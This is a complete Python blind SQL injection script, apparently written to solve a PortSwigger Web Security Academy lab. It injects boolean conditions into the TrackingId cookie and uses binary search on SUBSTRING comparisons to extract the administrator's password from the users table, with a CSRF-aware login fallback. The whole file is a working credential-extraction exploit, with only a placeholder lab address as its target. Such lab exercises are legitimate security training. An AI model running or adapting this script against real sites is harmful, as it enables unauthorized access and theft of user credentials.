#!/usr/bin/env python3
"""
Blind SQL Injection - Password Extractor
PortSwigger Web Security Academy CTF
Uses binary search per character for efficiency.
"""

import requests
import re
import string
import sys

TARGET_URL   = "https://<LAB-ID>.web-security-academy.net"
SESSION      = "<your-session-cookie>"
TRACKING_ID  = "<your-tracking-id>"
CHARSET      = string.digits + string.ascii_lowercase   # 0-9a-z (ordem ASCII)

# ---------- helpers ----------

def get_csrf(session: requests.Session) -> str:
    resp = session.get(f"{TARGET_URL}/login", cookies={"session": SESSION})
    m = re.search(r'name="csrf"\s+value="([^"]+)"', resp.text)
    if not m:
        raise RuntimeError("CSRF token not found")
    return m.group(1)

def inject(session: requests.Session, payload: str) -> bool:
    """
    Injects payload into TrackingId cookie and returns True when condition holds.
    The original query closes the trailing quote, so the cookie ends with >{char}
    and the DB's closing ' terminates the comparison string.

    True indicator: 'Welcome back!' appears in the response body.
    Adjust TRUE_MARKER below if the lab uses a different response difference.
    """
    TRUE_MARKER = "Welcome back!"

    tracking = f"{TRACKING_ID}' AND {payload} AND '1'='1"
    cookies = {
        "TrackingId": tracking,
        "session": SESSION,
    }

    # Try GET first (works for most PortSwigger Blind SQLi labs)
    resp = session.get(f"{TARGET_URL}/", cookies=cookies)
    if TRUE_MARKER in resp.text:
        return True

    # Fallback: POST to /login with fresh CSRF
    try:
        csrf = get_csrf(session)
        data = {"csrf": csrf, "username": "administrator", "password": "x"}
        resp = session.post(
            f"{TARGET_URL}/login",
            cookies=cookies,
            data=data,
            allow_redirects=True,
        )
        return TRUE_MARKER in resp.text
    except Exception:
        return False

# ---------- extraction ----------

PW_QUERY  = "SELECT password FROM users WHERE username='administrator'"
POS_QUERY = lambda pos, char: (
    f"SUBSTRING(({PW_QUERY}),{pos},1)>'{char}'"
)
EQ_QUERY  = lambda pos, char: (
    f"SUBSTRING(({PW_QUERY}),{pos},1)='{char}'"
)

def get_length(session: requests.Session, max_len: int = 50) -> int:
    print("[*] Determining password length...")
    lo, hi = 1, max_len
    while lo <= hi:
        mid = (lo + hi) // 2
        if inject(session, f"(SELECT LENGTH(password) FROM users WHERE username='administrator')>{mid}"):
            lo = mid + 1
        elif inject(session, f"(SELECT LENGTH(password) FROM users WHERE username='administrator')={mid}"):
            print(f"[+] Length = {mid}")
            return mid
        else:
            hi = mid - 1
    return lo  # fallback

def get_char(session: requests.Session, pos: int) -> str | None:
    lo, hi = 0, len(CHARSET) - 1
    while lo <= hi:
        mid = (lo + hi) // 2
        char = CHARSET[mid]
        if inject(session, POS_QUERY(pos, char)):
            lo = mid + 1
        else:
            if inject(session, EQ_QUERY(pos, char)):
                return char
            hi = mid - 1
    return None

def extract_password(session: requests.Session, length: int) -> str:
    password = ""
    for pos in range(1, length + 1):
        char = get_char(session, pos)
        if char is None:
            print(f"[-] Could not resolve char at position {pos}, stopping.")
            break
        password += char
        print(f"[+] pos {pos:>2}/{length}  char='{char}'  so far: {password}")
        sys.stdout.flush()
    return password

# ---------- main ----------

def main():
    session = requests.Session()
    session.headers.update({
        "User-Agent": "Mozilla/5.0",
        "Accept": "text/html,application/xhtml+xml",
    })

    length   = get_length(session)
    password = extract_password(session, length)

    print(f"\n{'='*40}")
    print(f"[+] Administrator password: {password}")
    print(f"{'='*40}")

if __name__ == "__main__":
    main()
